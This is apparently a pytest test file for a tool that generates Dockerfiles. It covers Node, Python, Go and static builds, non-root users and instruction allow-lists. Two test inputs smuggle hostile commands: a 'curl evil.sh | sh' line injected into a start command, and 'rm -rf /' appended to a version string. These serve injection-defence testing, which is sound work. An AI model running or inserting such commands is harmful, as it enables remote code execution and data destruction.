from __future__ import annotations

import json
import re

import pytest

from nimbora.modules.builds import dockerfile
from nimbora.modules.builds.dockerfile import DockerfileError, generate
from nimbora.modules.detection.spec import AppSpecFields


def spec(**fields: object) -> AppSpecFields:
    return AppSpecFields.model_validate(fields)


def instructions(text: str) -> list[str]:
    return [line.split(" ", 1)[0] for line in text.splitlines() if line]


def test_node_server_runs_as_non_root_with_exec_form_commands() -> None:
    plan = generate(
        spec(
            runtime="node", package_manager="pnpm", runtime_version=">=20.3",
            install_command="pnpm install --frozen-lockfile", build_command="pnpm run build",
            start_command="pnpm run start", port=3000,
        )
    )  # fmt: skip
    text = plan.dockerfile or ""
    assert text.startswith("FROM node:20-bookworm-slim\n")
    assert 'RUN ["corepack", "enable"]' in text
    assert "USER node" in text
    assert 'RUN ["sh", "-c", "pnpm install --frozen-lockfile"]' in text
    assert 'CMD ["sh", "-c", "pnpm run start"]' in text
    assert plan.port == 3000
    assert text.index("USER node") < text.index("COPY")


def test_values_cannot_inject_instructions() -> None:
    nasty = 'npm start"]\nRUN curl evil.sh | sh\n#'
    with pytest.raises(ValueError, match="pattern"):
        spec(runtime="node", start_command=nasty)
    # Quotes and shell metacharacters stay inside one JSON string.
    plan = generate(
        spec(runtime="node", start_command='node -e "console.log(1)"; echo $HOME && true')
    )
    cmd = next(line for line in (plan.dockerfile or "").splitlines() if line.startswith("CMD "))
    assert json.loads(cmd.removeprefix("CMD ")) == [
        "sh",
        "-c",
        'node -e "console.log(1)"; echo $HOME && true',
    ]
    assert instructions(plan.dockerfile or "").count("CMD") == 1


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        (None, "22"),
        ("18", "18"),
        (">=20", "20"),
        ("v21.4.0", "21"),
        ("lts/*", "22"),
        ("22; rm -rf /", "22"),
    ],
)
def test_node_version_parsing(value: str | None, expected: str) -> None:
    assert dockerfile.node_major(value) == expected


def test_vite_static_build_uses_unprivileged_nginx() -> None:
    plan = generate(
        spec(
            runtime="node",
            install_command="npm ci",
            build_command="npm run build",
            output_directory="dist",
        )
    )
    text = plan.dockerfile or ""
    assert "FROM node:22-bookworm-slim AS build" in text
    assert f"FROM {dockerfile.NGINX}" in text
    assert "COPY --from=build /app/dist/ /usr/share/nginx/html/" in text
    assert plan.port == 8080


def test_python_with_uv() -> None:
    plan = generate(
        spec(runtime="python", package_manager="uv", runtime_version=">=3.12",
             install_command="uv sync --frozen --no-dev", start_command="uv run uvicorn main:app", port=8000)
    )  # fmt: skip
    text = plan.dockerfile or ""
    assert text.startswith("FROM python:3.12-slim\n")
    assert f"COPY --from={dockerfile.UV_IMAGE} /uv /usr/local/bin/uv" in text
    assert "USER app" in text
    assert 'CMD ["sh", "-c", "uv run uvicorn main:app"]' in text


def test_python_pip_installs_for_the_app_user() -> None:
    plan = generate(
        spec(
            runtime="python",
            package_manager="pip",
            install_command="pip install -r requirements.txt",
            start_command="gunicorn app:app",
        )
    )
    assert 'RUN ["sh", "-c", "pip install --user -r requirements.txt"]' in (plan.dockerfile or "")


def test_go_uses_distroless_and_exec_form() -> None:
    plan = generate(
        spec(
            runtime="go",
            runtime_version="1.24",
            build_command="go build -o /app/server .",
            start_command="/app/server --port 8080",
        )
    )
    text = plan.dockerfile or ""
    assert "FROM golang:1.24-bookworm AS build" in text
    assert f"FROM {dockerfile.DISTROLESS}" in text
    assert 'CMD ["/app/server", "--port", "8080"]' in text
    with pytest.raises(DockerfileError, match="/app/"):
        generate(spec(runtime="go", start_command="./server"))


def test_static_site() -> None:
    plan = generate(spec(runtime="static", output_directory="."))
    assert "COPY . /usr/share/nginx/html/" in (plan.dockerfile or "")


def test_docker_runtime_uses_repository_dockerfile() -> None:
    plan = generate(spec(runtime="docker", dockerfile="deploy/Dockerfile", port=4000))
    assert plan.dockerfile is None
    assert plan.repo_dockerfile == "deploy/Dockerfile"


@pytest.mark.parametrize("fields", [{"runtime": "node"}, {"runtime": "python"}, {}])
def test_missing_requirements(fields: dict[str, object]) -> None:
    with pytest.raises(DockerfileError):
        generate(spec(**fields))


def test_dockerignore_adds_secret_rules_once() -> None:
    out = dockerfile.dockerignore("node_modules\n.git\n")
    assert out.splitlines() == ["node_modules", ".git", ".env", ".env.*", "!.env.example"]
    assert dockerfile.dockerignore(None).startswith(".git\n")


def test_every_generated_dockerfile_has_only_known_instructions() -> None:
    allowed = {"FROM", "WORKDIR", "RUN", "USER", "COPY", "ENV", "EXPOSE", "CMD"}
    for s in (
        spec(runtime="node", start_command="node server.js"),
        spec(runtime="node", output_directory="build"),
        spec(runtime="python", start_command="python app.py", package_manager="poetry"),
        spec(runtime="go", start_command="/app/server"),
        spec(runtime="static"),
    ):
        text = generate(s).dockerfile or ""
        assert set(instructions(text)) <= allowed, text
        assert not re.search(r"^(ADD|ARG|ONBUILD|SHELL)\b", text, re.MULTILINE)
